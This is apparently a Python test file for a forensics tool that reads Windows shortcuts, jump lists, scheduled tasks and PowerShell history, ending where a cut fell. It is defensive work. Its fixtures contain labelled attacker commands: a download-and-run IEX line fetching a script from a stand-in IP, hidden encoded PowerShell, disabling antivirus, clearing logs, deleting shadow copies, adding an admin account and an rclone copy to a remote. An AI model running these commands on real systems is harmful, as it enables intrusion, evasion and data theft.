"""Shortcuts, jump lists, scheduled tasks and PowerShell history: docs/evidence/links.js and the files
docs/evidence/links.make.js writes.

Everything is made up (tests/evidence_links.js has the files: the machine ws01, the server FS01, the account
j.example). tests/data/links holds five files the maker wrote, and nothing Windows wrote: a shortcut Windows
writes names the machine that wrote it.

No file here, and none these tests write, is a shortcut whose arguments are an encoded command or are hidden
behind blank space. Those two are only made and read in memory: a virus scanner takes them off a disk
(Microsoft Defender calls the padded one Exploit:Win32/Kloshag).

On Windows the reader and the maker are also checked against Windows itself. Nothing is installed and
nothing is left behind: the files go in a temporary folder.

- the shell (WScript.Shell) opens every shortcut the maker writes and must give back its target, arguments,
  folder and name;
- the shell writes two shortcuts, and the reader must read them;
- Windows' compound-file code (ole32) opens every jump list the maker writes and must find every stream;
  it then writes the same streams afresh, with small and with large sectors, and the reader must read
  those exactly as it read the maker's;
- Task Scheduler reads every task the maker writes into a definition in memory, registering nothing, and
  must give back the program, the arguments, the account and the trigger.

`python tests/test_evidence_links.py --write-fixtures` writes tests/data/links again.
"""
from __future__ import annotations

import base64
import ctypes
import getpass
import json
import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import unittest
import xml.etree.ElementTree as ET
from datetime import datetime, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
FIXTURES = Path(__file__).resolve().parent / "data" / "links"
KEPT = ("staff-list.xlsx.lnk", "2026.xlsx.lnk", "Updater.lnk", "9b9cdc69c1c24e2b.automaticDestinations-ms", "Updater")
HOME = "Users\\j.example"
RECENT = HOME + "\\AppData\\Roaming\\Microsoft\\Windows\\Recent"
SCHEMA = "http://schemas.microsoft.com/windows/2004/02/mit/task"
# Every element Microsoft's task schema has that the maker may write.
TASK_NAMES = {"Task", "RegistrationInfo", "Date", "Author", "URI", "Triggers", "LogonTrigger", "BootTrigger", "CalendarTrigger", "TimeTrigger", "StartBoundary", "Enabled",
              "ScheduleByDay", "DaysInterval", "Repetition", "Interval", "StopAtDurationEnd", "Principals", "Principal", "UserId", "LogonType", "RunLevel", "Settings",
              "MultipleInstancesPolicy", "DisallowStartIfOnBatteries", "StopIfGoingOnBatteries", "AllowHardTerminate", "StartWhenAvailable", "RunOnlyIfNetworkAvailable",
              "IdleSettings", "StopOnIdleEnd", "RestartOnIdle", "AllowStartOnDemand", "Hidden", "RunOnlyIfIdle", "WakeToRun", "ExecutionTimeLimit", "Priority",
              "Actions", "Exec", "Command", "Arguments", "WorkingDirectory"}


def at(text: str) -> int:
    return int(datetime.strptime(text, "%Y-%m-%d %H:%M:%S").replace(tzinfo=timezone.utc).timestamp())


T = at("2026-03-12 23:40:00")
UNDATED = "This task does not say when it was made: the file's own times in the file list are the next place to look."


def node(*args: str):
    """Runs the harness. None when there is no Node, or it is older than 20."""
    try:
        done = subprocess.run(["node", str(ROOT / "tests" / "evidence_links.js"), str(ROOT), *args], capture_output=True, text=True, encoding="utf-8")
    except FileNotFoundError:
        return None
    if done.returncode == 3:
        return None
    if done.returncode:
        raise AssertionError(done.stderr[:2000])
    return json.loads(done.stdout)


def powershell(script: str, folder: str):
    """Runs a script with TRAWL_FOLDER set, and gives back what it wrote as JSON. None when it cannot be run.

    The script uses no double quotes, so it goes on the command line as it is, and its answer comes back as
    base64, so no console's character set gets a say."""
    program = shutil.which("powershell") or shutil.which("pwsh")
    if not program:
        return None
    script += "; [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes((ConvertTo-Json $out -Depth 5 -Compress)))"
    try:
        done = subprocess.run([program, "-NoProfile", "-NonInteractive", "-Command", script], capture_output=True, text=True, timeout=120, env={**os.environ, "TRAWL_FOLDER": folder})
    except (OSError, subprocess.TimeoutExpired):
        return None
    if done.returncode or not done.stdout.strip():
        return None
    return json.loads(base64.b64decode(done.stdout.strip().splitlines()[-1]).decode("utf-8"))


class Storage:
    """Windows' own compound-file code, ole32: it reads and writes the kind of file a jump list is."""

    READ, READWRITE, EXCLUSIVE, CREATE, DOCFILE = 0, 2, 0x10, 0x1000, 5

    def __init__(self):
        from ctypes import wintypes

        class Guid(ctypes.Structure):
            _fields_ = [("a", ctypes.c_uint32), ("b", ctypes.c_uint16), ("c", ctypes.c_uint16), ("d", ctypes.c_ubyte * 8)]

        class Stat(ctypes.Structure):
            _fields_ = [("name", ctypes.c_void_p), ("type", wintypes.DWORD), ("size", ctypes.c_uint64), ("mtime", wintypes.FILETIME), ("ctime", wintypes.FILETIME),
                        ("atime", wintypes.FILETIME), ("mode", wintypes.DWORD), ("locks", wintypes.DWORD), ("clsid", Guid), ("state", wintypes.DWORD), ("reserved", wintypes.DWORD)]

        class Options(ctypes.Structure):
            _fields_ = [("version", ctypes.c_uint16), ("reserved", ctypes.c_uint16), ("sector", ctypes.c_uint32)]

        self.w, self.Stat, self.Options = wintypes, Stat, Options
        self.ole = ctypes.OleDLL("ole32")
        self.storage = Guid(0x0000000B, 0, 0, (ctypes.c_ubyte * 8)(0xC0, 0, 0, 0, 0, 0, 0, 0x46))
        for call in (self.ole.StgOpenStorageEx, self.ole.StgCreateStorageEx):
            call.argtypes = [wintypes.LPCWSTR, wintypes.DWORD, wintypes.DWORD, wintypes.DWORD, ctypes.c_void_p, ctypes.c_void_p, ctypes.POINTER(Guid), ctypes.POINTER(ctypes.c_void_p)]
        self.ole.CoTaskMemFree.argtypes = [ctypes.c_void_p]
        self.ole.CoTaskMemFree.restype = None

    @staticmethod
    def call(obj, index, *args, types=()):
        table = ctypes.cast(obj, ctypes.POINTER(ctypes.POINTER(ctypes.c_void_p)))[0]
        return ctypes.WINFUNCTYPE(ctypes.HRESULT, ctypes.c_void_p, *types)(table[index])(obj, *args)

    @staticmethod
    def release(obj):
        table = ctypes.cast(obj, ctypes.POINTER(ctypes.POINTER(ctypes.c_void_p)))[0]
        ctypes.WINFUNCTYPE(ctypes.c_ulong, ctypes.c_void_p)(table[2])(obj)

    def streams(self, path: str) -> dict:
        """Every stream of a compound file as Windows reads it: its name and its bytes."""
        w, to, storage, found = self.w, ctypes.POINTER, ctypes.c_void_p(), {}
        self.ole.StgOpenStorageEx(path, self.READ | self.EXCLUSIVE, self.DOCFILE, 0, None, None, ctypes.byref(self.storage), ctypes.byref(storage))
        try:
            walk = ctypes.c_void_p()
            self.call(storage, 11, 0, None, 0, ctypes.byref(walk), types=(w.DWORD, ctypes.c_void_p, w.DWORD, to(ctypes.c_void_p)))  # EnumElements
            try:
                while True:
                    stat, got = self.Stat(), ctypes.c_ulong()
                    self.call(walk, 3, 1, ctypes.byref(stat), ctypes.byref(got), types=(ctypes.c_ulong, to(self.Stat), to(ctypes.c_ulong)))  # Next
                    if not got.value:
                        break
                    name = ctypes.wstring_at(stat.name)
                    self.ole.CoTaskMemFree(stat.name)
                    if stat.type != 2:
                        continue
                    stream = ctypes.c_void_p()
                    self.call(storage, 4, name, None, self.READ | self.EXCLUSIVE, 0, ctypes.byref(stream), types=(w.LPCWSTR, ctypes.c_void_p, w.DWORD, w.DWORD, to(ctypes.c_void_p)))  # OpenStream
                    try:
                        data, read = ctypes.create_string_buffer(max(1, stat.size)), ctypes.c_ulong()
                        self.call(stream, 3, data, stat.size, ctypes.byref(read), types=(ctypes.c_void_p, ctypes.c_ulong, to(ctypes.c_ulong)))  # Read
                        if read.value != stat.size:
                            raise AssertionError(f"{name}: {read.value} of {stat.size} bytes")
                        found[name] = data.raw[:read.value]
                    finally:
                        self.release(stream)
            finally:
                self.release(walk)
        finally:
            self.release(storage)
        return found

    def write(self, path: str, streams: dict, sector: int) -> None:
        """A compound file written by Windows, with these streams and sectors of this many bytes."""
        w, storage, options = self.w, ctypes.c_void_p(), self.Options(1, 0, sector)
        self.ole.StgCreateStorageEx(path, self.CREATE | self.READWRITE | self.EXCLUSIVE, self.DOCFILE, 0, ctypes.byref(options), None, ctypes.byref(self.storage), ctypes.byref(storage))
        try:
            for name, data in streams.items():
                stream = ctypes.c_void_p()
                self.call(storage, 3, name, self.CREATE | self.READWRITE | self.EXCLUSIVE, 0, 0, ctypes.byref(stream), types=(w.LPCWSTR, w.DWORD, w.DWORD, w.DWORD, ctypes.POINTER(ctypes.c_void_p)))  # CreateStream
                try:
                    wrote = ctypes.c_ulong()
                    self.call(stream, 4, data, len(data), ctypes.byref(wrote), types=(ctypes.c_char_p, ctypes.c_ulong, ctypes.POINTER(ctypes.c_ulong)))  # Write
                    if wrote.value != len(data):
                        raise AssertionError(f"{name}: wrote {wrote.value} of {len(data)} bytes")
                finally:
                    self.release(stream)
            self.call(storage, 9, 0, types=(w.DWORD,))  # Commit
        finally:
            self.release(storage)


class Reader(unittest.TestCase):
    """What the reader says of files the maker wrote, of files that are something else, and of damaged ones."""

    @classmethod
    def setUpClass(cls):
        cls.c = node("cases")
        cls.l = node("looks")
        if cls.c is None:
            raise unittest.SkipTest("Node 20 or newer is not installed")

    def events(self, name, count):
        got = self.c[name]
        self.assertEqual(len(got.get("events", [])), count, name)
        for e in got.get("events", []):
            self.assertGreater(e["t"], 0)
            self.assertRegex(e["what"], r"^[A-Z].*[^.]$")
            self.assertTrue(e["from"])
            self.assertLessEqual(len(e["detail"]), 400)
        return got.get("events", [])

    def only_list(self, name, title):
        got = self.c[name]
        self.assertNotIn("events", got, name)
        self.assertEqual([l["title"] for l in got["lists"]], [title], name)
        return got["lists"][0]

    # Shortcuts

    def test_a_recent_shortcut_is_a_file_opened_first_and_last(self):
        last, first = self.events("recent", 2)
        self.assertEqual(self.c["recent"]["what"], "Shortcut")
        self.assertEqual((last["t"], last["kind"], last["what"]), (T, "opened", "Opened"))
        self.assertEqual((first["t"], first["kind"], first["what"]), (T - 86400, "opened", "First opened"))
        for e in (last, first):
            self.assertEqual(e["path"], "E:\\Payroll\\staff-list.xlsx")
            self.assertEqual(e["who"], "j.example")
            self.assertEqual(e["from"], "staff-list.xlsx.lnk, in " + RECENT)
            self.assertTrue(e["detail"].startswith("On a removable drive (label BACKUP, serial 1A2B-3C4D); on the machine ws01; "), e["detail"])
            self.assertIn("target made 2026-03-10 16:06:40, changed 2026-03-12 22:40:00, 48,200 bytes", e["detail"])

    def test_one_time_is_one_event(self):
        self.assertEqual([e["what"] for e in self.events("once", 1)], ["Opened"])
        self.assertEqual([(e["what"], e["t"]) for e in self.events("onlyMade", 1)], [("First opened", T - 86400)])

    def test_a_shortcut_with_no_times_goes_in_a_list(self):
        got = self.only_list("share", "Recent files, from shortcuts")
        self.assertEqual(got["rows"], [{"text": "\\\\FS01\\Finance\\Budget\\2026.xlsx", "note": "On a network share, \\\\FS01\\Finance; on the machine fs01"}])
        self.assertEqual((got["who"], got["t"]), ("j.example", 0))
        self.assertEqual(self.only_list("noWhere", "Recent files, from shortcuts")["rows"][0]["text"], "E:\\Payroll\\staff-list.xlsx")

    def test_a_shortcut_kept_elsewhere_was_made_not_opened(self):
        (made,) = self.events("startup", 1)
        self.assertEqual((made["kind"], made["what"], made["t"]), ("shortcut", "Shortcut made", T))
        self.assertEqual(made["path"], "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe")
        self.assertEqual(made["command"], made["path"] + " -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA")
        self.assertIn("arguments: -nop -w hidden -enc ", made["detail"])
        self.assertTrue(made["from"].endswith("Start Menu\\Programs\\Startup"))
        self.assertEqual([(e["what"], e["t"]) for e in self.events("desktop", 2)], [("Shortcut changed", T), ("Shortcut made", T - 500)])
        self.assertTrue(self.only_list("desktopNoTimes", "Shortcuts")["rows"][0]["text"].endswith("-enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"))
        (script,) = self.events("script", 1)
        self.assertEqual(script["command"], script["path"] + " -NoProfile -File C:\\Users\\Public\\update.ps1")

    def test_drives_and_shares(self):
        (mapped,) = self.events("mapped", 1)
        self.assertEqual(mapped["path"], "\\\\FS01\\Finance\\Budget\\2026 Überblick.xlsx")
        self.assertEqual(mapped["detail"], "On a network share, \\\\FS01\\Finance, mapped as Z:")
        (folder,) = self.events("folder", 1)
        self.assertEqual(folder["path"], "D:\\Projekte\\Übersicht 2026")
        self.assertTrue(folder["detail"].startswith("Drive label Dätä, serial DEAD-BEEF"), folder["detail"])
        (cd,) = self.events("cd", 1)
        self.assertTrue(cd["detail"].startswith("On a CD or DVD (label INSTALL, serial "), cd["detail"])
        (deep,) = self.events("deepShare", 1)
        self.assertEqual(deep["path"], "\\\\fs01.example.internal\\Staff Files$\\HR\\2026\\Leavers & joiners (final).docx")
        self.assertEqual(deep["detail"], "On a network share, \\\\fs01.example.internal\\Staff Files$")

    def test_arguments_hidden_behind_blank_space_are_said(self):
        (padded,) = self.events("padded", 1)
        self.assertEqual(padded["command"], "C:\\Windows\\System32\\cmd.exe /c calc.exe")
        self.assertIn("arguments padded with blank space, which hides them in the shortcut's own window: /c calc.exe", padded["detail"])

    # Jump lists

    def test_a_jump_list_is_what_one_program_opened(self):
        got, events = self.c["jump"], self.events("jump", 3)
        self.assertEqual((got["what"], got["records"], got["from"], got["to"]), ("Jump list of Notepad", 3, T - 7200, T))
        self.assertEqual([e["path"] for e in events], ["C:\\Users\\j.example\\Documents\\notes.txt", "E:\\Payroll\\staff-list.xlsx", "\\\\FS01\\Finance\\Budget\\2026.xlsx"])
        self.assertEqual([e["t"] for e in events], [T, T - 600, T - 7200])
        self.assertEqual({(e["kind"], e["what"], e["who"]) for e in events}, {("opened", "Opened", "j.example")})
        self.assertEqual([e["from"] for e in events], [f"9b9cdc69c1c24e2b.automaticDestinations-ms, DestList entry {n}" for n in (1, 2, 3)])
        self.assertTrue(events[0]["detail"].startswith("In the jump list of Notepad, used 3 times; "), events[0]["detail"])
        self.assertTrue(events[1]["detail"].startswith("In the jump list of Notepad, used once, pinned; on a removable drive (label BACKUP, serial 1A2B-3C4D); on the machine ws01"))
        self.assertTrue(events[2]["detail"].startswith("In the jump list of Notepad, used 12 times; on a network share, \\\\FS01\\Finance; on the machine fs01"))

    def test_every_version_of_the_list_reads_the_same(self):
        want = [(e["t"], e["path"], e["from"]) for e in self.c["jump"]["events"]]
        for name in ("jump1", "jump3", "jump6"):
            self.assertEqual([(e["t"], e["path"], e["from"]) for e in self.events(name, 3)], want, name)
            self.assertNotIn("notes", self.c[name], name)
        # Windows 7 kept no count of uses.
        self.assertNotIn("used", self.c["jump1"]["events"][0]["detail"])
        self.assertEqual([e["detail"] for e in self.c["jump3"]["events"]], [e["detail"] for e in self.c["jump"]["events"]])
        self.assertEqual([e["detail"] for e in self.c["jump6"]["events"]], [e["detail"] for e in self.c["jump"]["events"]])

    def test_the_program_comes_from_the_file_name(self):
        self.assertEqual(self.c["jumpUnknown"]["what"], "Jump list of an unknown program")
        self.assertIn("an unknown program (AppID aabbccddeeff11)", self.c["jumpUnknown"]["events"][0]["detail"])
        self.assertEqual(self.c["jumpOtherName"]["what"], "Jump list of an unknown program")
        self.assertEqual(len(self.events("jumpOtherName", 3)), 3)

    def test_the_table_of_programs_is_what_windows_would_work_out(self):
        got = node("programs")
        self.assertEqual(got["wrong"], [])
        self.assertEqual(got["checked"], 191)
        self.assertEqual((got["quickAccess"], got["padded"], got["unknown"], got["notAnId"]), ("File Explorer's Quick Access", "Notepad", "an unknown program", "an unknown program"))

    def test_empty_undated_and_long_jump_lists(self):
        self.assertEqual(self.c["jumpEmpty"], {"what": "Jump list of Notepad", "records": 0, "notes": ["This jump list is empty."]})
        undated = self.only_list("jumpNoTime", "Recent files, from jump lists")
        self.assertEqual(undated["rows"][0]["text"], "C:\\Users\\j.example\\Documents\\undated.txt")
        many = self.c["jumpMany"]
        self.assertEqual((many["records"], many["events"], many["to"], many["from"]), (300, 300, T, T - 299 * 97))
        self.assertEqual(many["last"]["from"], "9b9cdc69c1c24e2b.automaticDestinations-ms, DestList entry 12c")

    def test_a_custom_jump_list_is_a_list(self):
        got = self.only_list("custom", "Jump list items a program set")
        self.assertEqual((self.c["custom"]["what"], self.c["custom"]["records"]), ("Jump list Google Chrome made for itself", 3))
        chrome = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe "
        self.assertEqual(got["rows"], [{"text": chrome + "https://intranet.example/payroll", "note": "Payroll - Example Intranet"},
                                       {"text": chrome + "https://files.example/upload", "note": "Upload - Example Files"}, {"text": chrome + "--incognito", "note": ""}])
        self.assertEqual((got["from"], got["who"]), ("5d696d521de238c3.customDestinations-ms (Google Chrome)", "j.example"))
        self.assertEqual(len(self.only_list("customOtherName", "Jump list items a program set")["rows"]), 3)
        self.assertEqual(self.c["customEmpty"]["notes"], ["There are no shortcuts in it."])

    # Scheduled tasks

    def test_a_task_is_an_event_and_a_program(self):
        got = self.c["task"]
        (made,) = self.events("task", 1)
        self.assertEqual((got["what"], made["kind"], made["what"], made["t"], made["who"]), ("Scheduled task", "task", "Scheduled task made", T, "FS01\\j.example"))
        self.assertEqual((made["path"], made["command"]), ("C:\\Users\\Public\\rclone.exe", "C:\\Users\\Public\\rclone.exe copy D:\\Shares remote:backup"))
        self.assertEqual(made["detail"], "Task \\Updater; runs as SYSTEM, with the highest rights it has; when anyone signs in; hidden")
        self.assertEqual(made["from"], "Windows\\System32\\Tasks\\Updater, RegistrationInfo, Date")
        (program,) = got["programs"]
        self.assertEqual((program["path"], program["by"], program["who"], program["first"], program["last"], program["count"]), ("C:\\Users\\Public\\rclone.exe", "task", "SYSTEM", T, 0, 0))
        facts = {f["label"]: f["value"] for f in program["facts"]}
        self.assertEqual(facts, {"Task": "\\Updater", "Runs as": "SYSTEM, with the highest rights it has", "When": "When anyone signs in", "Arguments": "copy D:\\Shares remote:backup",
                                 "Author": "FS01\\j.example", "Hidden": "Yes"})
        self.assertLessEqual(len(program["facts"]), 8)
        self.assertEqual(program["from"], "Windows\\System32\\Tasks\\Updater, Actions, Exec")
        self.assertIn("time zone", got["notes"][0])

    def test_a_task_with_no_date_is_only_a_program(self):
        got = self.c["taskDeep"]
        self.assertNotIn("events", got)
        (program,) = got["programs"]
        facts = {f["label"]: f["value"] for f in program["facts"]}
        self.assertEqual((program["first"], program["who"]), (0, "FS01\\svc-backup"))
        self.assertEqual((facts["Task"], facts["When"], facts["Runs as"]), ("\\Example\\Backup\\Sync", "Every day at 02:00, then every 15 minutes", "FS01\\svc-backup"))
        self.assertEqual(got["notes"], [UNDATED])
        bare = {f["label"]: f["value"] for f in self.c["taskBare"]["programs"][0]["facts"]}
        self.assertEqual((self.c["taskBare"]["programs"][0]["path"], bare["Arguments"], bare["When"]), ("C:\\Program Files\\Example & Co\\run <1>.exe", "/a \"b c\" & d", "Only when something starts it"))

    def test_when_a_task_runs_is_in_plain_words(self):
        when = lambda name: {f["label"]: f["value"] for f in self.c[name]["programs"][0]["facts"]}["When"]
        self.assertEqual(when("taskOnce"), "Once on 2026-03-12 at 23:40")
        self.assertEqual(when("taskStartup"), "When the computer starts")
        self.assertEqual(self.c["taskStartup"]["programs"][0]["who"], "NETWORK SERVICE")
        # A task file is read wherever it was kept.
        self.assertEqual(self.c["taskOnce"]["events"][0]["from"], "Users\\Public\\task.xml, RegistrationInfo, Date")

    def test_a_task_that_starts_no_program_lists_none(self):
        got = self.c["taskHandler"]
        self.assertNotIn("programs", got)
        self.assertNotIn("events", got)
        # A PC has two hundred tasks like it: what it starts is in `task`, and there is no note on each.
        self.assertNotIn("notes", got)
        self.assertEqual(got["task"], {"name": "\\Microsoft\\Windows\\Example\\Tidy", "program": "", "command": "", "handler": True, "off": True, "hidden": False,
                                       "runsAs": "anyone in the Users group", "when": "When Windows signals a change (WnfStateChange); When the computer is idle", "author": ""})

    def test_every_task_says_what_it_runs(self):
        self.assertEqual(self.c["task"]["task"], {"name": "\\Updater", "program": "C:\\Users\\Public\\rclone.exe", "command": "C:\\Users\\Public\\rclone.exe copy D:\\Shares remote:backup", "handler": False, "off": False,
                                                  "hidden": True, "runsAs": "SYSTEM, with the highest rights it has", "when": "When anyone signs in", "author": "FS01\\j.example"})
        self.assertEqual((self.c["taskDeep"]["task"]["name"], self.c["taskDeep"]["task"]["author"]), ("\\Example\\Backup\\Sync", "Example Software Ltd"))
        # A part of Windows, with no date and nothing else in the file.
        got = self.l["comWindows"]
        self.assertEqual((got["task"]["handler"], got["task"]["program"], got["task"]["command"]), (True, "", ""))
        self.assertFalse({"notes", "events", "programs"} & set(got))
        self.assertTrue(self.l["comElsewhere"]["task"]["handler"])
        self.assertEqual(self.l["comElsewhere"]["notes"], [UNDATED])
        self.assertEqual((self.l["nothing"]["task"]["handler"], self.l["nothing"]["notes"]), (False, ["This task has no program to run.", UNDATED]))
        kinds = {name for name, got in self.c.items() if isinstance(got, dict) and got.get("what") == "Scheduled task"}
        for name in kinds:
            self.assertEqual(set(self.c[name]["task"]), {"name", "program", "command", "handler", "off", "hidden", "runsAs", "when", "author"}, name)
        self.assertEqual(len(kinds), 7)

    def test_a_date_with_a_time_zone_is_put_in_utc(self):
        (made,) = self.events("taskZone", 1)
        self.assertEqual(made["t"], at("2026-03-12 22:40:00"))
        self.assertEqual((made["who"], made["command"]), ("", "\"C:\\Program Files\\Example & Co\\run.exe\" /a <b>"))
        self.assertNotIn("notes", self.c["taskZone"])

    # PowerShell history

    def test_history_is_a_list_newest_first_with_what_is_worth_a_look(self):
        got = self.only_list("history", "PowerShell commands typed")
        self.assertEqual((self.c["history"]["what"], self.c["history"]["records"], got["who"], got["t"]), ("PowerShell command history", 22, "j.example", T))
        self.assertEqual((got["rows"][0], got["rows"][-1]), ({"text": "ping fs01", "note": ""}, {"text": "whoami", "note": ""}))
        notes = {row["text"]: row["note"] for row in got["rows"]}
        for text, note in {
            "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')": "Downloads code and runs it",
            "iwr https://files.example/tool.zip -OutFile C:\\Users\\Public\\tool.zip": "Downloads from the internet",
            "powershell -nop -w hidden -ExecutionPolicy Bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA": "An encoded command, hidden until it is decoded",
            "Set-MpPreference -DisableRealtimeMonitoring $true": "Turns off virus scanning",
            "Add-MpPreference -ExclusionPath C:\\Users\\Public": "Keeps something out of virus scanning",
            "wevtutil cl Security": "Clears an event log", "Clear-EventLog -LogName System": "Clears an event log",
            "vssadmin delete shadows /all /quiet": "Deletes shadow copies, Windows' own backups",
            ".\\rclone.exe copy D:\\Shares remote:backup": "Names rclone, which copies files to cloud storage",
            "net user support (hidden) /add": "Adds an account",  # the password it was given is never shown
            "net localgroup administrators support /add": "Puts an account in an administrators group",
            "Remove-Item (Get-PSReadlineOption).HistorySavePath": "Clears or turns off this history",
            "Get-ChildItem C:\\Users\\Public": "", "Get-Help Set-ExecutionPolicy -Examples": "",
        }.items():
            self.assertEqual(notes[text], note, text)
        self.assertEqual(sum(1 for row in got["rows"] if row["note"]), 17)
        self.assertEqual(self.c["history"]["notes"], ["This file keeps no times: it has the order the commands were typed in, not when."])

    def test_a_long_history_keeps_the_newest_200_and_the_older_ones_worth_a_look(self):
        got = self.c["historyLong"]
        self.assertEqual(got["records"], 453)
        self.assertIn("Only the newest 200 of its 453 commands are listed.", got["notes"])
        newest, older = got["lists"]
        self.assertEqual((newest["title"], newest["count"], newest["longest"]), ("PowerShell commands typed", 200, 500))
        self.assertEqual(newest["first"][0], {"text": "wevtutil cl System", "note": "Clears an event log"})
        self.assertTrue(newest["first"][1]["text"].endswith("…"))
        self.assertEqual((older["title"], older["first"]), ("Older PowerShell commands worth a look", [{"text": "net user early (hidden) /add", "note": "Adds an account"}]))

    def test_other_histories_and_other_encodings(self):
        self.assertEqual(self.only_list("historyOtherHost", "PowerShell commands typed")["rows"], [{"text": "whoami", "note": ""}])
        self.assertEqual(self.c["historyEmpty"], {"what": "PowerShell command history", "records": 0, "notes": ["The history is empty."]})
        self.assertEqual([row["text"] for row in self.only_list("historyWide", "PowerShell commands typed")["rows"]], ["wevtutil cl Security", "whoami"])

    # Opening one file

    @staticmethod
    def fields(view):
        return {row["cells"][0]: row["cells"][1] for row in view["rows"]}

    def test_a_shortcut_opens_as_everything_it_holds(self):
        got = self.l["shortcut"]
        self.assertEqual((got["title"], got["total"], got["notes"], got["filters"]), ("Shortcut to staff-list.xlsx", len(got["rows"]), [], []))
        self.assertEqual([c["label"] for c in got["columns"]], ["Field", "Value"])
        f = self.fields(got)
        self.assertEqual({k: f[k] for k in ("Target", "Arguments", "Working folder", "Icon", "Description", "Opens", "Runs as administrator")},
                         {"Target": "E:\\Payroll\\staff-list.xlsx", "Arguments": "--api-key (hidden) /p:(hidden) --open", "Working folder": "E:\\Payroll", "Icon": "C:\\Windows\\System32\\shell32.dll, number 4",
                          "Description": "Pay list", "Opens": "as a button on the taskbar", "Runs as administrator": "Yes"})
        self.assertEqual((f["Target made"], f["Target last changed"], f["Target last opened"]), ("2026-03-10 16:06:40 UTC", "2026-03-12 22:40:00 UTC", "2026-03-12 23:40:00 UTC"))
        self.assertEqual((f["Drive type"], f["Drive label"], f["Drive serial number"], f["Machine"]), ("A removable drive", "BACKUP", "1A2B-3C4D", "ws01"))
        self.assertEqual((f["Network card address (MAC)"], f["Target given its number"], f["Moved from another drive"]), ("02:00:5E:00:53:01", "2026-03-07 04:46:40 UTC", "Yes"))
        self.assertTrue(f["Target's number"].endswith("-02005e005301}"))
        self.assertEqual((f["Target's record in the file table"], f["First opened"], f["Last opened"]), ("48,211, use 3", "2026-03-11 23:40:00 UTC", "2026-03-12 23:40:00 UTC"))
        # One that was given no card, icon or move says nothing of them.
        plain = self.fields(self.l["plain"])
        self.assertFalse({"Network card address (MAC)", "Icon", "Moved from another drive", "Runs as administrator", "First opened"} & set(plain))
        self.assertEqual(plain["Shortcut last changed"], "2026-03-12 23:40:00 UTC")
        self.assertEqual(self.fields(self.l["encodedLink"])["Decoded"], "IEX (New-Object Net.WebClient)")
        share = self.fields(self.l["shareLink"])
        self.assertEqual((share["Network share"], share["Mapped as"]), ("\\\\FS01\\Finance", "Z:"))

    def test_a_shortcut_to_a_web_page_gives_the_address(self):
        last, first = self.l["web"]["events"]
        self.assertEqual((last["what"], first["what"], last["t"], first["t"]), ("Web page opened", "Web page first opened", T, T - 60))
        self.assertEqual((last["path"], last["detail"]), ("", "https://intranet.example/payroll?token=(hidden)"))
        self.assertNotIn("notes", self.l["web"])
        self.assertEqual(self.fields(self.l["webLook"])["Target"], "https://intranet.example/payroll?token=(hidden)")

    def test_a_jump_list_opens_as_a_row_for_each_entry(self):
        got = self.l["jump"]
        self.assertEqual((got["title"], got["total"], got["sort"], got["desc"]), ("Jump list of Notepad", 3, "t", True))
        self.assertEqual([c["label"] for c in got["columns"]], ["When", "Path", "Times opened", "Pinned", "Drive serial", "Machine"])
        self.assertEqual([r["cells"] for r in got["rows"]], [[T, "C:\\Users\\j.example\\Documents\\notes.txt", 3, "", "25A0-5475", "ws01"], [T - 600, "E:\\Payroll\\staff-list.xlsx", 1, "Yes", "1A2B-3C4D", "ws01"],
                                                             [T - 7200, "\\\\FS01\\Finance\\Budget\\2026.xlsx", 12, "", "", "fs01"]])
        more = {m["label"]: m["value"] for m in got["rows"][1]["more"]}
        self.assertEqual((more["Drive label"], more["Drive type"], more["Entry"]), ("BACKUP", "A removable drive", "2"))
        self.assertEqual({f["id"]: [(o["label"], o["n"]) for o in f["options"]] for f in got["filters"]},
                         {"drive": [("A fixed drive", 1), ("A network share", 1), ("A removable drive", 1)], "machine": [("ws01", 2), ("fs01", 1)], "pinned": [("Yes", 1), ("Not pinned", 2)]})
        self.assertIn("AppID", self.l["jumpUnknown"]["notes"][0])
        self.assertEqual((self.l["jumpEmpty"]["total"], self.l["jumpEmpty"]["notes"], self.l["jumpEmpty"]["filters"]), (0, ["This jump list is empty."], []))

    def test_search_filters_order_and_pages(self):
        paths = lambda name: [r["cells"][1].split("\\")[-1] for r in self.l[name]["rows"]]
        self.assertEqual((paths("jumpFind"), self.l["jumpFind"]["total"]), (["staff-list.xlsx"], 1))
        self.assertEqual(paths("jumpFilter"), ["notes.txt", "staff-list.xlsx"])
        # What the other filters leave decides a choice's number, so a machine not ticked still says how many it has.
        self.assertEqual([(o["value"], o["n"]) for f in self.l["jumpFilter"]["filters"] if f["id"] == "machine" for o in f["options"]], [("ws01", 2), ("fs01", 1)])
        self.assertEqual(paths("jumpTwo"), ["staff-list.xlsx"])
        self.assertEqual(paths("jumpSort"), ["staff-list.xlsx", "notes.txt", "2026.xlsx"])
        self.assertEqual(paths("jumpNoSuch"), ["notes.txt", "staff-list.xlsx", "2026.xlsx"])
        self.assertEqual([(m["total"], m["n"]) for m in self.l["many"]], [(300, 200), (300, 100), (300, 1), (300, 0), (300, 300), (300, 0)])
        self.assertTrue(self.l["many"][1]["first"].endswith("report 200.docx"))
        (long,) = self.l["manyLong"]["rows"]
        self.assertEqual(len({m["label"]: m["value"] for m in long["more"]}["Arguments"]), 3000)

    def test_a_custom_jump_list_opens_as_its_items(self):
        got = self.l["custom"]
        self.assertEqual([c["label"] for c in got["columns"]], ["Order", "Name", "Opens", "Arguments"])
        self.assertEqual([r["cells"][1:] for r in got["rows"]], [["Payroll - Example Intranet", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "https://intranet.example/payroll"],
                                                                 ["Upload - Example Files", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "https://files.example/upload"],
                                                                 ["", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "--incognito"]])
        self.assertEqual(self.l["customUnknown"]["title"], "Jump list of a program whose items start chrome.exe")

    def test_a_task_opens_as_what_it_does_with_its_own_file_one_step_in(self):
        got = self.l["task"]
        f = self.fields(got)
